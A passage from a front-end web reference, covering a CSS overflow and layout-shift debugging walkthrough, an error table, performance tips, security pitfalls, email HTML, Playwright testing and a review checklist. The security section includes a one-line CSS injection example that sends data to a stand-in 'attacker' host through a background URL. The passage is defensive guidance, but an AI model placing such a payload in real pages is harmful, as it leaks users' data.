3. Ask the layout engine why the container is not clipping: select `.table-wrap`, check the Computed pane for `overflow-x`. It reads `visible`. The stylesheet says `overflow-x: auto`, so something later won. The Styles pane lists both rules and strikes through the loser — a global `@layer reset { .table-wrap { overflow: visible } }`-style reset, or more often `.table-wrap { overflow: visible !important }` from a print stylesheet that was never scoped.
4. Confirm the cascade, not the file: `getComputedStyle($0).overflowX` gives `visible`, and the Styles pane shows the winner with a file and line. That is the whole diagnosis; the rest is a one-line fix — remove the `!important`, or move the print rules into `@media print`.
5. Check the second symptom separately, because two reports are usually two defects. "The page jumps" is CLS: the Performance panel with "Layout shifts" recorded, or the Rendering drawer's Layout Shift Regions overlay, which flashes the shifted area. The shift is the logo image with no `width`/`height`, so the header grows by 40 px after the image loads and everything below it moves.
6. Fix, then lock it in a test, because the same table will be copied into the next page:

```js
test('invoices table scrolls inside its wrapper, not the page', async ({ page }) => {
  await page.setViewportSize({ width: 375, height: 667 });
  await page.goto('/invoices');
  const pageOverflow = await page.evaluate(() =>
    document.documentElement.scrollWidth - document.documentElement.clientWidth);
  expect(pageOverflow).toBeLessThanOrEqual(1);
  await expect(page.locator('.table-wrap')).toHaveCSS('overflow-x', 'auto');
});
```

The transferable parts: reproduce at the reported width in the built artefact, find the offender with a measurement rather than an eye, read the cascade in the Styles pane instead of re-reading the file, and treat each symptom as its own defect until proven otherwise.

## Error decoder

| Message | What it means | What to do |
|---|---|---|
| `Refused to apply style ... MIME type ('text/html')` | The CSS path is wrong and the server returned the 404 page | Fix the path and the case; check the Network tab for a 404 |
| `Uncaught SyntaxError: Unexpected token '<'` | A `<script src>` points at HTML, not JS | Correct the `src`, or the build output path |
| `Mixed Content: requested an insecure resource` | HTTPS page loading `http://` assets | Use `https://` or a protocol-relative path |
| `blocked by CORS policy: No 'Access-Control-Allow-Origin'` | Font, image or module fetched cross-origin without a header | Serve from the same origin, or add the header server-side |
| `Refused to load ... violates the Content Security Policy` | A CSP directive blocks the resource | Add a nonce or hash, or widen the directive narrowly |
| `[Violation] 'click' handler took 240ms` | A long task blocking the main thread | Break the work up, or move it to a worker |
| `[DOM] Found 2 elements with non-unique id` | Duplicate `id`, so `label for`, `aria-*` and `getElementById` hit the wrong node | Make ids unique; use classes for styling |
| `An invalid form control with name='x' is not focusable` | A hidden or `display:none` field is `required`, so submit is blocked silently | Drop `required`, or hide with a technique that keeps it focusable |
| `stylelint: Unexpected unknown property "colr"` | Typo the browser silently drops | Fix the property name |
| `html-validate: <div> is not permitted as child of <ul>` | Invalid content model, restructured by the parser | Use `<li>`, or change the parent |
| `The resource ... was preloaded using link preload but not used` | Preload hint for something the page never uses | Remove the preload; it competes for bandwidth |
| `Font from origin ... has been blocked ... CORS` | Webfont fetched cross-origin without CORS headers | Serve fonts from the same origin or add `Access-Control-Allow-Origin` |
| `Failed to execute 'appendChild' on 'Node'` | The parent is `null` — the script ran before the element existed | Move the script to the end, use `defer`, or wait for `DOMContentLoaded` |

## Performance

The cost is network first (bytes, then round trips, then render-blocking requests), then layout and paint, then main-thread JavaScript. Measure with Lighthouse for the lab number and CrUX for what real users get, then reproduce in the Performance panel with CPU throttling at 4x — an unthrottled profile of a fast machine hides almost every real problem.

The three Core Web Vitals and what moves them: LCP is dominated by the hero image or the render-blocking stylesheet; INP by long tasks on the main thread; CLS by images and embeds without dimensions and by fonts that swap. TTFB is worth reading too, because no amount of CSS fixes a slow server.

1. Ship less. Unused CSS is routinely more than half the stylesheet; split per page or purge, and check the coverage view in DevTools.
2. Inline critical CSS for the first viewport, defer the rest, and never chain `@import` — each one is a serial round trip.
3. Images: correct intrinsic size via `srcset`/`sizes`, AVIF or WebP, `loading="lazy"` below the fold, `fetchpriority="high"` on the LCP image only, and explicit dimensions so nothing shifts.
4. Fonts: subset to the glyphs used, `woff2`, `font-display: swap`, preload only the face above the fold, and `size-adjust` to match the fallback metrics.
5. Stop layout thrash in JS: read all geometry first, then write. Interleaved `offsetHeight` reads after style writes force a synchronous layout each time.
6. Animate only `transform` and `opacity` — they are compositor-only. Animating `width`, `top`, `height` or `box-shadow` runs layout or paint on every frame.
7. `content-visibility: auto` with `contain-intrinsic-size` on long lists skips rendering of offscreen sections.
8. Add `contain: layout paint` to self-contained widgets so style and layout work stays inside them.

A common waste of time is optimising selector performance — "deep selectors are slow" — on a modern engine that matches right to left and treats selector cost as noise beside network and layout. Minifying a 12 KB stylesheet, hand-ordering properties for the parser, or pre-emptively adding `will-change` everywhere are the same category of work: `will-change` promotes layers, which raises memory and paint cost instead of lowering it. The other reliable waste is optimising a lab score: a 100 on Lighthouse with a 6-second TTFB on real devices is a worse page than a 92 with a fast server.

## Security

- **`innerHTML` with untrusted data** is the standard XSS entry point. Use `textContent`, and a maintained sanitizer only when HTML genuinely must be preserved; enable Trusted Types so the assignment cannot happen at all.
- **No Content-Security-Policy** lets any injected string execute. Ship a policy with nonces or hashes and no `unsafe-inline`; a CSP is the difference between a reflected string and a breach. Remember that an inline `style="..."` attribute needs `style-src 'unsafe-inline'` or a hash — which is one more reason styles belong in a stylesheet.
- **Third-party CSS or JS from a CDN without `integrity`** is a supply-chain hole — whoever controls the CDN controls your origin. Add Subresource Integrity plus `crossorigin`, or self-host.
- **`target="_blank"` without `rel="noopener"`** lets the opened page rewrite yours through `window.opener`. Modern browsers imply it, but state it for older ones and for `noopener`'s sibling `noreferrer`.
- **CSS injection from user-controlled style values** is real exfiltration: a `background: url(https://attacker/?v=...)` or an injected `@import` leaks data and can restyle a login form. Never interpolate user input into a stylesheet; restrict it to a validated allowlist of tokens.
- **No `frame-ancestors` / `X-Frame-Options`** allows clickjacking — your page framed invisibly under a decoy. Send `frame-ancestors 'none'` unless embedding is a feature.
- **`postMessage` without an origin check** accepts commands from any frame. Always compare `event.origin` against an allowlist before acting on `event.data`.
- **Sensitive fields without `autocomplete` hints and a form posting over HTTP** leak credentials to the network and to the password manager. Use `autocomplete="current-password"`, HTTPS only, and never put tokens in URLs.

## Email HTML

Email is HTML from 2003 running on engines that make 2003 look modern, and it is worth one page in a reference because the same team usually owns it.

The constraints are load-bearing. Outlook on Windows renders with Word's engine: no `flex`, no `grid`, unreliable `float`, no `max-width` on a `div`, no `background-image` without VML. Gmail strips `<style>` in some contexts and the `<head>` in others, so styles must be inlined. Many clients ignore `rem`, `@media` is unreliable outside a few, and every client has its own dark-mode inversion that rewrites your colours.

```html
<!doctype html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>Your invoice</title>
</head>
<body style="margin:0;padding:0;background:#f4f4f5;">
  <!-- preheader: the grey line in the inbox list, hidden in the body -->
  <div style="display:none;max-height:0;overflow:hidden;opacity:0;">
    Invoice 4471 for December is ready to download.
  </div>

  <table role="presentation" width="100%" cellpadding="0" cellspacing="0" border="0" style="background:#f4f4f5;">
    <tr><td align="center" style="padding:24px 12px;">
        <table role="presentation" width="600" cellpadding="0" cellspacing="0" border="0"
               style="width:600px;max-width:600px;background:#ffffff;border-radius:8px;">
          <tr>
            <td style="padding:24px;font-family:Arial,Helvetica,sans-serif;font-size:16px;line-height:1.5;color:#18181b;">
              <h1 style="margin:0 0 16px;font-size:22px;">Invoice 4471</h1>
              <p style="margin:0 0 16px;">December is ready to download.</p>
              <a href="https://acme.example/invoices/4471" style="display:inline-block;padding:12px 20px;background:#1d4ed8;color:#fff;text-decoration:none;">Download the PDF</a>
            </td>
          </tr>
        </table>
    </td></tr>
  </table>
</body>
</html>
```

Rules that hold across clients: tables for structure with `role="presentation"` so the accessibility tree does not announce a layout grid; a fixed 600 px container with `width` *and* `max-width` on the inner table; inline styles on every element that needs one, with a `<style>` block only as a progressive enhancement for the clients that honour it; absolute `https://` URLs for every image and link, since there is no base URL; `alt` text on every image because most clients block images by default; a plain-text alternative that a human wrote; and `color` plus `background-color` set together, or dark mode inverts one without the other and the button becomes white on white.

Conditional comments are the only way to target Outlook, and they are ordinary HTML comments to everyone else:

```html
<!--[if mso]>
<table role="presentation" width="600"><tr><td>
<![endif]-->
```

Test in the real clients, not in a browser: Outlook Windows, Gmail app on Android and iOS, Apple Mail, and one corporate filter. Litmus or Email on Acid batch it; free test accounts do it slowly. "It renders in Chrome" is not a claim about any email client.

The one structural rule: keep the email template separate from the web template. Sharing a component library across the two means every web change breaks the email, and every email constraint (`table`, inline styles) infects the site.

## Testing and CI

Test rendered behavior in a browser; static validation alone cannot prove that layout, form behavior, focus order or responsive states work. Use fixtures that exercise long translated labels, narrow viewports, keyboard-only navigation, reduced motion, missing images, form errors and zoom/reflow. Assert observable outcomes such as visible labels, accessible names, navigation destinations and whether content overflows the viewport.

A practical project pipeline can combine:

```bash
npx playwright test
```

with HTML validation through the [W3C Markup Validator](https://validator.w3.org/) and accessibility scans using Playwright's [accessibility testing guidance](https://playwright.dev/docs/accessibility-testing). Configure Playwright projects for the browsers and viewport sizes that the product supports; do not assume Chromium behavior proves WebKit or Firefox behavior. Automated accessibility tools catch only a subset of issues: keep manual keyboard, screen-reader, zoom and high-contrast checks in the release checklist. Validate CSS with the project's chosen CSS parser/linter, but do not treat a clean linter as proof of visual correctness.

Sources: [W3C Markup Validation Service](https://validator.w3.org/about.html), [Playwright browser testing](https://playwright.dev/docs/browsers), [Playwright accessibility testing](https://playwright.dev/docs/accessibility-testing).

## Review checklist

1. Viewport meta present, and the layout survives 360 px wide with no horizontal scroll.
2. `box-sizing: border-box` set globally; no fixed `height` on anything containing text.
3. Semantic landmarks and real `<button>`/`<a>` elements instead of clickable `div`s; no interactive element nested inside another.
4. Every image has `alt` and dimensions; every input has a `<label for>` or `aria-label`; ids are unique.
5. Focus is visible and the tab order matches the visual order; `outline` is not suppressed without a `:focus-visible` replacement.
6. Contrast checked at 4.5:1 for body text and 3:1 for large text and UI boundaries; no meaning carried by colour alone.
7. Specificity is flat and single-class; every `!important` has a comment saying why; layer order declared once at the top.
8. `prefers-reduced-motion` respected; animations touch only `transform` and `opacity`.
9. No `innerHTML` with data that came from a user, a URL or an API; CSP present and not `unsafe-inline`.
10. Fonts and images are sized, subset and lazy where appropriate — no layout shift on load.
11. Logical properties used for anything directional, so RTL does not need a second stylesheet.
12. Markup validates, and any validator warning that was deliberately ignored is explained in the diff.
13. Every page works with JavaScript disabled for its content and navigation, or the failure is deliberate and documented; a print stylesheet exists where printing is likely, with `break-inside: avoid` on cards and tables.

## Primary sources and version checks

- [WHATWG HTML Living Standard](https://html.spec.whatwg.org/multipage/)
- [MDN HTML reference](https://developer.mozilla.org/en-US/docs/Web/HTML)
- [MDN CSS reference](https://developer.mozilla.org/en-US/docs/Web/CSS)
- [CSS Cascading and Inheritance Level 5](https://drafts.csswg.org/css-cascade-5/)
- [CSS Containment Module Level 3 — container queries](https://drafts.csswg.org/css-contain-3/)
- [W3C WCAG 2.2 Recommendation](https://www.w3.org/TR/WCAG22/)
- [web-platform-dx Baseline status](https://web-platform-dx.github.io/web-features/)
